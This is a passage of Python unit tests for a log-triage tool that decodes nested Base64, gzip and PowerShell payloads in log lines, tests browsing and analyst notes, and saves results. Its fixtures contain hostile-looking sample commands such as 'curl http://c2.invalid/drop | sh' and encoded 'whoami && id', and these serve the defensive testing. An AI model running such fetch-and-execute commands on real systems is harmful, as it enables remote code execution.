            lh._save_triage_state(state_path, {
                "removed": [], "history": [], "dirty": False,
                "default_save_path": lh._default_cleaned_path(orig_csv),
                "last_saved_path": "",
                "default_decoded_path": default_dec_csv,
                "last_decoded_path": "",
            })

            rm_file = os.path.join(tmp, "rm.txt")
            with open(rm_file, "w", encoding="utf-8") as rfh:
                rfh.write(f"{offsets[1]}\n")
            p_rm = subprocess.run(
                [sys.executable, "-B", script, "--_triage", "remove", state_path, fzf_in, rm_file],
                stdin=subprocess.DEVNULL, capture_output=True, text=True,
            )
            self.assertEqual(p_rm.returncode, 0, p_rm.stderr)
            self.assertTrue(lh._load_triage_state(state_path)["dirty"])

            # Default decoded save writes both kept rows (#1 decoded recursively, #3 plain)
            p_sd = subprocess.run(
                [sys.executable, "-B", script, "--_triage", "save-decoded", state_path, idx_path, "--no-tui"],
                stdin=subprocess.DEVNULL, capture_output=True, text=True,
            )
            self.assertEqual(p_sd.returncode, 0, p_sd.stderr)
            self.assertTrue(os.path.isfile(default_dec_csv))
            with open(default_dec_csv, encoding="utf-8", newline="") as dfh:
                d_rows = list(csv.DictReader(dfh))
            self.assertEqual(len(d_rows), 2)
            self.assertEqual(d_rows[0]["decoded_line"], "2026-12-14 09:00:00 ioc payload=curl http://c2.invalid/drop | sh")
            self.assertEqual(d_rows[0]["b64_max_depth"], "2")
            self.assertEqual(d_rows[1]["line"], "2026-12-14 09:02:00 ioc plain kept event")
            self.assertEqual(d_rows[1]["b64_count"], "0")
            self.assertFalse(lh._load_triage_state(state_path)["dirty"])
            with open(orig_csv, encoding="utf-8", newline="") as ofh:
                self.assertEqual(len(list(csv.DictReader(ofh))), 3)

            # Custom path + --decoded-only keeps only kept Base64 row (#1)
            custom_only = os.path.join(tmp, "kept_only_b64.csv")
            p_sd_only = subprocess.run(
                [
                    sys.executable, "-B", script, "--_triage", "save-decoded", state_path, idx_path,
                    "--decode-csv", custom_only, "--decoded-only", "--no-tui",
                ],
                stdin=subprocess.DEVNULL, capture_output=True, text=True,
            )
            self.assertEqual(p_sd_only.returncode, 0, p_sd_only.stderr)
            with open(custom_only, encoding="utf-8", newline="") as cfh:
                c_rows = list(csv.DictReader(cfh))
            self.assertEqual(len(c_rows), 1)
            self.assertEqual(c_rows[0]["hostname"], "web01")
            self.assertEqual(c_rows[0]["b64_max_depth"], "2")

    def test_browse_focus_column_list_and_preview(self) -> None:
        b64_cmd = base64.b64encode(b"whoami && id > /tmp/check").decode("ascii")
        with tempfile.TemporaryDirectory(prefix="mh_focus_") as tmp:
            def_csv = os.path.join(tmp, "defender.csv")
            with open(def_csv, "w", encoding="utf-8", newline="") as fh:
                w = csv.writer(fh)
                w.writerow(["Timestamp", "DeviceId", "DeviceName", "Account", "CommandLine"])
                w.writerow(["2026-12-27 10:00:00Z", "dev-uuid-000111222333", "web01", "svc_app", f"powershell -enc {b64_cmd}"])
                w.writerow(["2026-12-27 10:01:00Z", "dev-uuid-999888777666", "db01", "mysql", "mysqld --user=mysql"])

            # 1. iter_records_from_file extracts focus_text while preserving full flattened row in line
            recs = lh.load_records_from_file(def_csv, focus_col="CommandLine")
            self.assertEqual(len(recs), 2)
            self.assertEqual(recs[0].focus_text, f"powershell -enc {b64_cmd}")
            self.assertIn("dev-uuid-000111222333", recs[0].line)

            # Unknown focus column fails clearly listing available headers
            with self.assertRaises(ValueError) as ctx:
                lh.load_records_from_file(def_csv, focus_col="NoSuchColumn")
            self.assertIn("CommandLine", str(ctx.exception))

            # 2. ExternalMatchStore disk spill preserves focus_text
            with lh.ExternalMatchStore(sort_order="asc", chunk_size=1, cache_dir=tmp) as store:
                for r in recs:
                    store.add(r)
                self.assertGreaterEqual(store.spilled_runs, 1)
                spilled = list(store.iter_sorted())
            self.assertEqual([r.focus_text for r in spilled], [r.focus_text for r in recs])

            # 3. launch_fzf_browser puts CommandLine right after [ts] [host] and forwards --focus-col
            seen_cmds = []
            seen_stdins = []

            def fake_run(cmd, stdin=None, **kwargs):
                seen_cmds.append(list(cmd))
                seen_stdins.append(stdin.read() if stdin is not None else "")
                return subprocess.CompletedProcess(cmd, 0)

            with mock.patch("shutil.which", return_value="/usr/bin/fzf"), mock.patch("subprocess.run", side_effect=fake_run):
                rc = lh.launch_fzf_browser(
                    recs,
                    source_label="defender",
                    case_sensitive=False,
                    use_color=False,
                    focus_col="CommandLine",
                )
            self.assertEqual(rc, 0)
            lines_in = seen_stdins[0].splitlines()
            self.assertEqual(len(lines_in), 2)
            disp0 = lines_in[0].split("\t", 2)[2]
            self.assertIn(f"powershell -enc {b64_cmd}", disp0)
            self.assertIn("[DECODED: whoami && id > /tmp/check]", disp0)
            self.assertNotIn("dev-uuid-000111222333", disp0)
            self.assertNotIn("Account=", disp0)

            with mock.patch("shutil.which", return_value="/usr/bin/fzf"), mock.patch("subprocess.run", side_effect=fake_run):
                rc_nod = lh.launch_fzf_browser(
                    recs,
                    source_label="defender",
                    case_sensitive=False,
                    use_color=False,
                    focus_col="CommandLine",
                    decode_b64=False,
                )
            self.assertEqual(rc_nod, 0)
            self.assertNotIn("[DECODED:", seen_stdins[1].splitlines()[0])

            cmd0 = seen_cmds[0]
            self.assertTrue(any(a.startswith("--preview=") and "--focus-col CommandLine" in a for a in cmd0), cmd0)
            self.assertTrue(any(a.startswith("--bind=enter:execute(") and "--focus-col CommandLine" in a for a in cmd0), cmd0)
            self.assertTrue(any(a.startswith("--border-label=") and "focus=CommandLine" in a for a in cmd0), cmd0)

            # 4. format_expanded_record renders Focused Column block ahead of Pretty-Printed
            #    and decodes Base64 inside focus_text even when absent from line
            focus_only_rec = lh.LogMatch(
                file="hits.csv",
                line_no=5,
                ts="2026-12-27 10:00:00",
                keyword="k",
                match_text="k",
                line="plain outer line without b64",
                focus_text=f"cmd={b64_cmd}",
            )
            rendered = lh.format_expanded_record(
                focus_only_rec,
                index=1,
                total=1,
                use_color=False,
                decode_b64=True,
                focus_col="decoded_line",
            )
            self.assertIn("Focus   : decoded_line", rendered)
            self.assertIn("── Focused Column (decoded_line) ──", rendered)
            self.assertIn("whoami && id > /tmp/check", rendered)
            self.assertLess(
                rendered.index("── Focused Column (decoded_line) ──"),
                rendered.index("── Pretty-Printed"),
            )

            # 5. build_curses_list_rows searches focus_text
            self.assertEqual(lh.build_curses_list_rows([focus_only_rec], b64_cmd[:10]), [0])

    def test_browse_mode_ctrl_n_notes_dialog_preview_and_persistence(self) -> None:
        script = os.path.abspath(lh.__file__)
        b64_payload = base64.b64encode(b"id && uname -a").decode("ascii")
        matches = [
            lh.LogMatch(
                file="web.log", line_no=1, ts="2026-12-27 09:00:00", keyword="ioc", match_text="ioc",
                line=f"2026-12-27 09:00:00 ioc p={b64_payload}",
                ts_epoch=1798354800.0, source="nginx", hostname="web01", notes="existing",
            ),
            lh.LogMatch(
                file="app.log", line_no=2, ts="2026-12-27 09:01:00", keyword="ioc", match_text="ioc",
                line="2026-12-27 09:01:00 ioc suspicious POST /exec",
                ts_epoch=1798354860.0, source="jboss", hostname="app01",
            ),
            lh.LogMatch(
                file="db.log", line_no=3, ts="2026-12-27 09:02:00", keyword="ioc", match_text="ioc",
                line="2026-12-27 09:02:00 ioc query SELECT 1",
                ts_epoch=1798354920.0, source="mysql", hostname="db01",
            ),
        ]

        # 1. launch_fzf_browser wires ctrl-n, --_triage-state, and initial [NOTE: ...] badge without mutating clean input
        seen_cmds = []
        seen_stdins = []

        def fake_run(cmd, stdin=None, **kwargs):
            seen_cmds.append(list(cmd))
            seen_stdins.append(stdin.read() if stdin is not None else "")
            return subprocess.CompletedProcess(cmd, 0)

        with mock.patch("shutil.which", return_value="/usr/bin/fzf"), mock.patch("subprocess.run", side_effect=fake_run):
            rc = lh.launch_fzf_browser(matches, source_label="notes_test", case_sensitive=False, use_color=False)
        self.assertEqual(rc, 0)
        cmd0 = seen_cmds[0]
        self.assertTrue(any(a.startswith("--bind=ctrl-n:execute(") and "--_triage note" in a and "--_triage refresh" in a for a in cmd0), cmd0)
        self.assertTrue(any(a.startswith("--preview=") and "--_triage-state" in a for a in cmd0), cmd0)
        self.assertTrue(any(a.startswith("--header=") and "Ctrl-N: note" in a for a in cmd0), cmd0)
        self.assertIn("[NOTE: existing]", seen_stdins[0].splitlines()[0])

        # 2. Exercise --_triage note via temp editor (MOTLHALA_EDITOR), unchanged :q, abort :cq, clear, multi-row, refresh, preview, persistence
        with tempfile.TemporaryDirectory(prefix="mh_notes_") as tmp:
            idx_path = os.path.join(tmp, "records.jsonl")
            fzf_in = os.path.join(tmp, "fzf_input.txt")
            state_path = os.path.join(tmp, "triage_state.json")
            saved_csv = os.path.join(tmp, "noted.csv")
            saved_db = os.path.join(tmp, "noted.db")
            saved_dec = os.path.join(tmp, "noted_decoded.csv")
            seen_tmp_log = os.path.join(tmp, "editor_seen.jsonl")
            mock_editor = os.path.join(tmp, "mock_editor.py")

            with open(mock_editor, "w", encoding="utf-8") as efh:
                efh.write(
                    "import json, os, sys\n"
                    "path = sys.argv[1]\n"
                    "with open(path, 'r', encoding='utf-8') as f: before = f.read()\n"
                    "mode = os.environ.get('MOCK_ED_MODE', 'unchanged')\n"
                    "with open(os.environ['MOCK_ED_LOG'], 'a', encoding='utf-8') as lf:\n"
                    "    lf.write(json.dumps({'tmp': path, 'before': before, 'mode': mode}) + '\\n')\n"
                    "if mode == 'unchanged':\n"
                    "    sys.exit(0)\n"
                    "if mode == 'abort':\n"
                    "    with open(path, 'w', encoding='utf-8') as f: f.write('SHOULD NOT SAVE\\n')\n"
                    "    sys.exit(1)\n"
                    "if mode == 'clear':\n"
                    "    comments = [ln for ln in before.splitlines() if ln.lstrip().startswith('#')]\n"
                    "    with open(path, 'w', encoding='utf-8') as f: f.write('\\n'.join(comments) + '\\n')\n"
                    "    sys.exit(0)\n"
                    "if mode == 'write':\n"
                    "    comments = [ln for ln in before.splitlines() if ln.lstrip().startswith('#')]\n"
                    "    txt = os.environ.get('MOCK_ED_TEXT', '')\n"
                    "    with open(path, 'w', encoding='utf-8') as f:\n"
                    "        f.write(txt + '\\n\\n' + '\\n'.join(comments) + '\\n')\n"
                    "    sys.exit(0)\n"
                    "sys.exit(2)\n"
                )

            offsets = []
            with open(idx_path, "wb") as ifh, open(fzf_in, "w", encoding="utf-8") as ffh:
                for i, m in enumerate(matches, 1):
                    off = ifh.tell()
                    offsets.append(off)
                    rec = {
                        "idx": i, "total": len(matches), "file": m.file, "line_no": m.line_no,
                        "ts": m.ts, "ts_epoch": m.ts_epoch, "keyword": m.keyword, "match": m.match_text,
                        "line": m.line, "context_before": [], "context_after": [], "case_sensitive": False,
                        "source": m.source, "hostname": m.hostname, "notes": m.notes,
                    }
                    ifh.write((json.dumps(rec) + "\n").encode("utf-8"))
                    ffh.write(f"{i}\t{off}\t{m.line}\n")

            lh._save_triage_state(state_path, {
                "removed": [], "history": [], "dirty": False, "notes_dirty": False,
                "notes": {str(offsets[0]): "existing"},
                "default_save_path": saved_csv, "last_saved_path": "",
                "default_decoded_path": saved_dec, "last_decoded_path": "",
            })

            def _run_editor(target_offs: list[int], mode: str, text: str = "") -> None:
                off_f = os.path.join(tmp, "note_offs.txt")
                with open(off_f, "w", encoding="utf-8") as ofh:
                    for o in target_offs:
                        ofh.write(f"{o}\n")
                env = os.environ.copy()
                env["MOTLHALA_EDITOR"] = f"{sys.executable} {mock_editor}"
                env["MOCK_ED_MODE"] = mode
                env["MOCK_ED_TEXT"] = text
                env["MOCK_ED_LOG"] = seen_tmp_log
                p = subprocess.run(
                    [sys.executable, "-B", script, "--_triage", "note", state_path, idx_path, off_f, "--no-tui"],
                    capture_output=True, text=True, env=env,
                )
                self.assertEqual(p.returncode, 0, p.stderr)

            # Unchanged :q and abort :cq must leave row 1 untouched and NOT dirty state
            _run_editor([offsets[0]], "unchanged")
            _run_editor([offsets[0]], "abort")
            st_noop = lh._load_triage_state(state_path)
            self.assertFalse(st_noop["notes_dirty"])
            self.assertFalse(st_noop["dirty"])
            self.assertEqual(st_noop["notes"][str(offsets[0])], "existing")

            # Write multi-line note on row 2, overwrite row 1, multi-tag rows 2 & 3, then clear row 3 by wiping buffer
            _run_editor([offsets[1]], "write", "confirmed web shell\nstage2 C2 observed")
            _run_editor([offsets[0]], "write", "existing; decoded payload")
            _run_editor([offsets[1], offsets[2]], "write", "confirmed web shell\nescalated_triage")
            _run_editor([offsets[2]], "clear")

            # Verify editor saw '#' context headers and NO temp files leaked on disk
            with open(seen_tmp_log, encoding="utf-8") as lfh:
                ed_calls = [json.loads(ln) for ln in lfh if ln.strip()]
            self.assertEqual(len(ed_calls), 6)
            self.assertIn("# Analyst Note — Event #1", ed_calls[0]["before"])
            self.assertIn("# Lines starting with '#' are ignored.", ed_calls[0]["before"])
            self.assertIn("existing", ed_calls[0]["before"])
            for c_entry in ed_calls:
                self.assertFalse(os.path.exists(c_entry["tmp"]), f"Leaked temp file: {c_entry['tmp']}")

            st_after = lh._load_triage_state(state_path)
            self.assertTrue(st_after["notes_dirty"])
            self.assertEqual(st_after["notes"][str(offsets[0])], "existing; decoded payload")
            self.assertEqual(st_after["notes"][str(offsets[1])], "confirmed web shell\nescalated_triage")
            self.assertEqual(st_after["notes"][str(offsets[2])], "")

            # Refresh twice -> single-line badges appear cleanly with ZERO duplication
            r1 = subprocess.run(
                [sys.executable, "-B", script, "--_triage", "refresh", state_path, fzf_in],
                capture_output=True, text=True,
            )
            r2 = subprocess.run(
                [sys.executable, "-B", script, "--_triage", "refresh", state_path, fzf_in],
                capture_output=True, text=True,
            )
            self.assertEqual(r1.returncode, 0, r1.stderr)
            self.assertEqual(r1.stdout, r2.stdout)
            ref_lines = r1.stdout.splitlines()
            self.assertEqual(ref_lines[0].count("[NOTE:"), 1)
            self.assertIn("[NOTE: existing; decoded payload]", ref_lines[0])
            self.assertEqual(ref_lines[1].count("[NOTE:"), 1)
            self.assertIn("[NOTE: confirmed web shell escalated_triage]", ref_lines[1])
            self.assertNotIn("[NOTE:", ref_lines[2])

            # Preview overlays live multi-line note from --_triage-state
            prev = subprocess.run(
                [
                    sys.executable, "-B", script, "--_preview", idx_path, str(offsets[1]),
                    "--_triage-state", state_path, "--no-color",
                ],
                capture_output=True, text=True,
            )
            self.assertEqual(prev.returncode, 0, prev.stderr)
            self.assertIn("Note    : confirmed web shell\n          escalated_triage", prev.stdout)

            # Save to CSV, JSONL, and decoded CSV
            p_sc = subprocess.run(
                [sys.executable, "-B", script, "--_triage", "save", state_path, idx_path, "--save-cleaned", saved_csv, "--no-tui"],
                stdin=subprocess.DEVNULL, capture_output=True, text=True,
            )
            self.assertEqual(p_sc.returncode, 0, p_sc.stderr)
            self.assertFalse(lh._load_triage_state(state_path)["notes_dirty"])

            p_sd = subprocess.run(
                [sys.executable, "-B", script, "--_triage", "save-decoded", state_path, idx_path, "--decode-csv", saved_dec, "--no-tui"],
                stdin=subprocess.DEVNULL, capture_output=True, text=True,
            )
            self.assertEqual(p_sd.returncode, 0, p_sd.stderr)

            saved_jsonl = os.path.join(tmp, "noted.jsonl")
            p_jl = subprocess.run(
                [sys.executable, "-B", script, "--_triage", "save", state_path, idx_path, "--save-cleaned", saved_jsonl, "--no-tui"],
                stdin=subprocess.DEVNULL, capture_output=True, text=True,
            )
            self.assertEqual(p_jl.returncode, 0, p_jl.stderr)

            # Reload CSV, decoded CSV, and JSONL and verify multi-line notes survived round-trip
            reloaded_csv = lh.load_records_from_file(saved_csv)
            self.assertEqual(reloaded_csv[0].notes, "existing; decoded payload")
            self.assertEqual(reloaded_csv[1].notes, "confirmed web shell\nescalated_triage")
            self.assertEqual(reloaded_csv[2].notes, "")

            with open(saved_dec, encoding="utf-8", newline="") as dfh:
                dec_rows = list(csv.DictReader(dfh))
            self.assertEqual(dec_rows[0]["notes"], "existing; decoded payload")
            self.assertIn("id && uname -a", dec_rows[0]["decoded_line"])
            self.assertEqual(dec_rows[1]["notes"], "confirmed web shell\nescalated_triage")

            reloaded_jl = lh.load_records_from_file(saved_jsonl)
            self.assertEqual([r.notes for r in reloaded_jl], [r.notes for r in reloaded_csv])

    def test_search_embedded_payloads_live_load_merge_and_browser(self) -> None:
        script = os.path.abspath(lh.__file__)
        # Build 5 distinct obfuscated payloads hiding unique needles
        b64_nested = base64.b64encode(
            base64.b64encode(b"echo needle_b64_nested").decode("ascii").encode("ascii")
        ).decode("ascii")
        gz_b64 = base64.b64encode(gzip.compress(b"curl http://c2.invalid/needle_gz_drop")).decode("ascii")
        ps_u16 = base64.b64encode("Write-Host 'needle_ps_u16'".encode("utf-16le")).decode("ascii")

        zip_buf = io.BytesIO()
        with zipfile.ZipFile(zip_buf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
            zf.writestr("META-INF/script.groovy", "println 'needle_zip_member'")
        zip_b64 = base64.b64encode(zip_buf.getvalue()).decode("ascii")

        url_plain = "GET /search?q=needle%5Furl%5Fplain HTTP/1.1"
        url_b64_raw = base64.b64encode(b"id; echo needle_url_b64").decode("ascii")
        url_b64 = f"GET /run?p={url_b64_raw.replace('+', '%2B').replace('/', '%2F').replace('=', '%3D')}"

        # 1. Helper unit checks
        t_nest, _ = pl.extract_searchable_payload_text(f"d={b64_nested}")
        self.assertIn("needle_b64_nested", t_nest)
        t_gz, _ = pl.extract_searchable_payload_text(f"g={gz_b64}")
        self.assertIn("needle_gz_drop", t_gz)
        t_ps, _ = pl.extract_searchable_payload_text(f"enc={ps_u16}")
        self.assertIn("needle_ps_u16", t_ps)
        t_zip, _ = pl.extract_searchable_payload_text(f"jar={zip_b64}")
        self.assertIn("needle_zip_member", t_zip)
        t_url, _ = pl.extract_searchable_payload_text(url_plain)
        self.assertIn("needle_url_plain", t_url)
        t_ub64, _ = pl.extract_searchable_payload_text(url_b64)
        self.assertIn("needle_url_b64", t_ub64)
        self.assertEqual(pl.extract_searchable_payload_text("plain log message without encodings"), ("", []))

        with tempfile.TemporaryDirectory(prefix="mh_search_pay_") as tmp:
            log_file = os.path.join(tmp, "app.log")
            with open(log_file, "w", encoding="utf-8") as lfh:
                lfh.write(f"2026-12-28 09:00:00 app01 p1={b64_nested}\n")
                lfh.write(f"2026-12-28 09:01:00 app01 p2={gz_b64}\n")
                lfh.write(f"2026-12-28 09:02:00 win01 p3={ps_u16}\n")
                lfh.write(f"2026-12-28 09:03:00 app02 p4={zip_b64}\n")
                lfh.write(f"2026-12-28 09:04:00 web01 {url_plain}\n")
                lfh.write(f"2026-12-28 09:05:00 web01 {url_b64}\n")
                lfh.write("2026-12-28 09:06:00 web01 benign healthcheck OK\n")

            # 2. Live search WITHOUT --search-payloads finds 0 hits; WITH --search-payloads finds all 6
            cfg_off = lh.SearchConfig(
                keywords=(
                    ("needle_b64_nested", False),
                    ("needle_gz_drop", False),
                    ("needle_ps_u16", False),
                    ("needle_zip_member", False),
                    ("needle_url_plain", False),
                    ("needle_url_b64", False),
                ),
                case_sensitive=False,
                context=0,
                max_per_file=0,
                start_dt=None,
                end_dt=None,
                include_undated=True,
                ts_format="%Y-%m-%d %H:%M:%S",
                search_payloads=False,
            )
            res_off = lh.search_one_file(log_file, "none", os.path.getsize(log_file), cfg_off)
            self.assertEqual(res_off.match_count, 0)

            cfg_on = lh.SearchConfig(
                keywords=cfg_off.keywords,
                case_sensitive=False,
                context=0,
                max_per_file=0,
                start_dt=None,
                end_dt=None,
                include_undated=True,
                ts_format="%Y-%m-%d %H:%M:%S",
                search_payloads=True,
            )
            res_on = lh.search_one_file(log_file, "none", os.path.getsize(log_file), cfg_on)
            self.assertEqual(res_on.match_count, 6)
            self.assertEqual(set(res_on.keyword_counts.keys()), {k for k, _ in cfg_off.keywords})

            # 3. Saved CSV & JSONL --load + -k + --search-payloads, and --merge + -k + --search-payloads
            all_csv = os.path.join(tmp, "all.csv")
            all_jsonl = os.path.join(tmp, "all.jsonl")
            lh._write_matches_to_path(res_on.matches, all_csv)
            lh._write_matches_to_path(res_on.matches, all_jsonl)

            filtered_csv = os.path.join(tmp, "filtered_gz.csv")
            p_ld_csv = subprocess.run(
                [sys.executable, "-B", script, "--load", all_csv, "-k", "needle_gz_drop", "--search-payloads", "-o", filtered_csv, "--no-tui"],
                capture_output=True, text=True,
            )
            self.assertEqual(p_ld_csv.returncode, 0, p_ld_csv.stderr)
            loaded_gz = lh.load_records_from_file(filtered_csv)
            self.assertEqual(len(loaded_gz), 1)
            self.assertEqual(loaded_gz[0].keyword, "needle_gz_drop")

            filtered_jl_csv = os.path.join(tmp, "filtered_zip.csv")
            p_ld_jl = subprocess.run(
                [sys.executable, "-B", script, "--load", all_jsonl, "-k", "needle_zip_member", "--search-payloads", "-o", filtered_jl_csv, "--no-tui"],
                capture_output=True, text=True,
            )
            self.assertEqual(p_ld_jl.returncode, 0, p_ld_jl.stderr)
            loaded_zip = lh.load_records_from_file(filtered_jl_csv)
            self.assertEqual(len(loaded_zip), 1)
            self.assertEqual(loaded_zip[0].keyword, "needle_zip_member")

            merged_out = os.path.join(tmp, "merged_url.csv")
            p_m = subprocess.run(
                [sys.executable, "-B", script, "--merge", f"web={all_csv}", "-k", "needle_url_b64", "--search-payloads", "-o", merged_out, "--no-tui"],
                capture_output=True, text=True,
            )
            self.assertEqual(p_m.returncode, 0, p_m.stderr)
            loaded_m = lh.load_records_from_file(merged_out)
            self.assertEqual(len(loaded_m), 1)
            self.assertEqual(loaded_m[0].source, "web")
            self.assertEqual(loaded_m[0].keyword, "needle_url_b64")

            # 4. launch_fzf_browser(..., search_payloads=True) exposes [DECODED: ...] for live typing
            seen_cmds = []
            seen_stdins = []

            def fake_run(cmd, stdin=None, **kwargs):
                seen_cmds.append(list(cmd))
                seen_stdins.append(stdin.read() if stdin is not None else "")
                return subprocess.CompletedProcess(cmd, 0)

            with mock.patch("shutil.which", return_value="/usr/bin/fzf"), mock.patch("subprocess.run", side_effect=fake_run):
                rc_fzf = lh.launch_fzf_browser(
                    res_on.matches[:2],
                    source_label="pay_ui",
                    case_sensitive=False,
                    use_color=False,
                    search_payloads=True,
                )
            self.assertEqual(rc_fzf, 0)
            self.assertTrue(any("--border-label=" in a and "+payloads" in a for a in seen_cmds[0]), seen_cmds[0])
            in_lines = seen_stdins[0].splitlines()
            self.assertIn("[DECODED: echo needle_b64_nested]", in_lines[0])
            self.assertIn("[DECODED: curl http://c2.invalid/needle_gz_drop]", in_lines[1])

            # 5. build_curses_list_rows searches decoded_texts
            dec_list = [pl.summarize_decoded_payloads(m.line) for m in res_on.matches[:2]]
            self.assertEqual(lh.build_curses_list_rows(res_on.matches[:2], "needle_gz_drop", decoded_texts=dec_list), [1])

    def test_browse_csv_search_long_rows_case_insensitive_json_escapes_and_predecoded(self) -> None:
        # Prepare a GZIP+Base64 payload with JSON-escaped '/' and '=' (\u003d)
        raw_gz_b64 = base64.b64encode(gzip.compress(b"invoke json_escaped_gz_needle")).decode("ascii")
        json_esc_b64 = raw_gz_b64.replace("/", "\\/").replace("=", "\\u003d")
        long_pad = "x" * 8000
        plain_b64 = base64.b64encode(b"echo default_browse_decoded_needle").decode("ascii")

        with tempfile.TemporaryDirectory(prefix="mh_browse_fix_") as tmp:
            csv_path = os.path.join(tmp, "events.csv")
            with open(csv_path, "w", encoding="utf-8", newline="") as fh:
                w = csv.writer(fh)
                w.writerow(["hostname", "source", "ts", "line", "parsed_output"])
                # Row 1: word hidden past char 4,000 + lowercase text vs mixed-case query
                w.writerow(["web01", "nginx", "2026-12-28 10:00:00", f"{long_pad} groovyshell tail_after_8k_needle", ""])
                # Row 2: normal Base64 payload (must be searchable by default without --search-payloads)
                w.writerow(["app01", "jboss", "2026-12-28 10:01:00", f"cmd={plain_b64}", ""])
                # Row 3: JSON-escaped Base64 GZIP + JSON-escaped URL
                w.writerow(["app02", "jboss", "2026-12-28 10:02:00", f'{{"p":"{json_esc_b64}","u":"https:\\/\\/evil.invalid\\/drop_path"}}', ""])
                # Row 4: pre-decoded parsed_output column (not inside line)
                w.writerow(["db01", "mysql", "2026-12-28 10:03:00", "opaque binary event", "decoded_from_csv_col_needle"])

            recs = lh.load_records_from_file(csv_path)
            self.assertEqual(len(recs), 4)
            self.assertEqual(recs[3].decoded_text, "decoded_from_csv_col_needle")

            seen_cmds: list[list[str]] = []
            seen_stdins: list[str] = []

            def fake_run(cmd, stdin=None, **kwargs):
                seen_cmds.append(list(cmd))
                seen_stdins.append(stdin.read() if stdin is not None else "")
                return subprocess.CompletedProcess(cmd, 0)

            with mock.patch("shutil.which", return_value="/usr/bin/fzf"), mock.patch("subprocess.run", side_effect=fake_run):
                self.assertEqual(
                    lh.launch_fzf_browser(recs, source_label="csv", case_sensitive=False, use_color=False),
                    0,
                )
                self.assertEqual(
                    lh.launch_fzf_browser(recs, source_label="csv_cs", case_sensitive=True, use_color=False),
                    0,
                )

            self.assertIn("-i", seen_cmds[0])
            self.assertNotIn("+i", seen_cmds[0])
            self.assertIn("+i", seen_cmds[1])

            fzf_input = seen_stdins[0]
            self.assertIn("tail_after_8k_needle", fzf_input)
            self.assertIn("default_browse_decoded_needle", fzf_input)
            self.assertIn("json_escaped_gz_needle", fzf_input)
            self.assertIn("https://evil.invalid/drop_path", fzf_input)
            self.assertIn("decoded_from_csv_col_needle", fzf_input)

            # Verify directly against real fzf binary when available
            if shutil.which("fzf"):
                for query, expected_idx in (
                    ("tail_after_8k_needle", "1\t"),
                    ("GroovyShell", "1\t"),
                    ("default_browse_decoded_needle", "2\t"),
                    ("json_escaped_gz_needle", "3\t"),
                    ("https://evil.invalid/drop_path", "3\t"),
                    ("decoded_from_csv_col_needle", "4\t"),
                ):
                    p = subprocess.run(
                        ["fzf", "--delimiter=\t", "--with-nth=3..", "-i", "--exact", f"--filter={query}"],
                        input=fzf_input, text=True, capture_output=True,
                    )
                    self.assertEqual(p.returncode, 0, f"fzf failed for query={query!r}: {p.stderr}")
                    self.assertTrue(
                        p.stdout.startswith(expected_idx),
                        f"query={query!r} matched {p.stdout!r}, expected prefix {expected_idx!r}",
                    )

    def test_fzf_unfound_query_and_empty_offset_no_exception(self) -> None:
        script = os.path.abspath(lh.__file__)
        m = lh.LogMatch(
            file="app.log",
            line_no=1,
            ts="2026-12-27 10:00:00",
            keyword="ioc",
            match_text="ioc",
            line="2026-12-27 10:00:00 ioc hello world",
        )
        with tempfile.TemporaryDirectory(prefix="mh_fzf_empty_") as tmp:
            idx_p = os.path.join(tmp, "records.jsonl")
            rec_obj = {
                "idx": 1,
                "total": 1,
                "file": m.file,
                "line_no": m.line_no,
                "ts": m.ts,
                "keyword": m.keyword,
                "match": m.match_text,
                "line": m.line,
                "context_before": [],
                "context_after": [],
                "case_sensitive": False,
                "source": "",
            }
            with open(idx_p, "wb") as ifh:
                ifh.write((json.dumps(rec_obj) + "\n").encode("utf-8"))

            # Empty offset with non-matching query
            p_empty_q = subprocess.run(
                [sys.executable, "-B", script, "--_preview", idx_p, "", "--_query=nonexistent_needle", "--no-color"],
                capture_output=True, text=True,
            )
            self.assertEqual(p_empty_q.returncode, 0, p_empty_q.stderr)
            self.assertEqual(p_empty_q.stderr, "")
            self.assertIn("No matching events for: nonexistent_needle", p_empty_q.stdout)

            # Empty offset with empty query
            p_empty = subprocess.run(
                [sys.executable, "-B", script, "--_preview", idx_p, "", "--_query=", "--no-color"],
                capture_output=True, text=True,
            )
            self.assertEqual(p_empty.returncode, 0, p_empty.stderr)
            self.assertIn("No matching events.", p_empty.stdout)

            # Dash-prefixed query with empty offset must not trigger argparse error
            p_dash_empty = subprocess.run(
                [sys.executable, "-B", script, "--_preview", idx_p, "", "--_query=-enc", "--no-color"],
                capture_output=True, text=True,
            )
            self.assertEqual(p_dash_empty.returncode, 0, p_dash_empty.stderr)
            self.assertEqual(p_dash_empty.stderr, "")
            self.assertIn("No matching events for: -enc", p_dash_empty.stdout)

            # Dash-prefixed query with valid offset renders record cleanly
            p_dash_valid = subprocess.run(
                [sys.executable, "-B", script, "--_preview", idx_p, "0", "--_query=-enc", "--no-color"],
                capture_output=True, text=True,
            )
            self.assertEqual(p_dash_valid.returncode, 0, p_dash_valid.stderr)
            self.assertEqual(p_dash_valid.stderr, "")
            self.assertIn("hello world", p_dash_valid.stdout)

            # Out-of-range and non-integer offsets exit cleanly without traceback
            for bad_off in ("999999", "notanint"):
                p_bad = subprocess.run(
                    [sys.executable, "-B", script, "--_preview", idx_p, bad_off, "--no-color"],
                    capture_output=True, text=True,
                )
                self.assertEqual(p_bad.returncode, 0, p_bad.stderr)
                self.assertNotIn("Traceback", p_bad.stderr)
                self.assertNotIn("Traceback", p_bad.stdout)
                self.assertIn("No matching events.", p_bad.stdout)

            # --_preview-pager and --_export with empty offset exit 0 with no traceback
            p_pager = subprocess.run(
                [sys.executable, "-B", script, "--_preview-pager", idx_p, "", "--_query=nonexistent_needle", "--no-color"],
                capture_output=True, text=True,
            )
            self.assertEqual(p_pager.returncode, 0, p_pager.stderr)
            self.assertEqual(p_pager.stderr, "")

            p_exp = subprocess.run(
                [sys.executable, "-B", script, "--_export", idx_p, "", "--no-tui"],
                capture_output=True, text=True,
            )
            self.assertEqual(p_exp.returncode, 0, p_exp.stderr)
            self.assertEqual(p_exp.stderr, "")

        # launch_fzf_browser treats fzf exit code 1 (no match) as 0 and preserves exit code 2 (error)
        with mock.patch("shutil.which", return_value="/usr/bin/fzf"):
            with mock.patch("subprocess.run", return_value=subprocess.CompletedProcess(["fzf"], 1)):
                self.assertEqual(
                    lh.launch_fzf_browser([m], source_label="nomatch", case_sensitive=False, use_color=False),
                    0,
                )
            with mock.patch("subprocess.run", return_value=subprocess.CompletedProcess(["fzf"], 2)):
                self.assertEqual(
                    lh.launch_fzf_browser([m], source_label="err", case_sensitive=False, use_color=False),
                    2,
                )

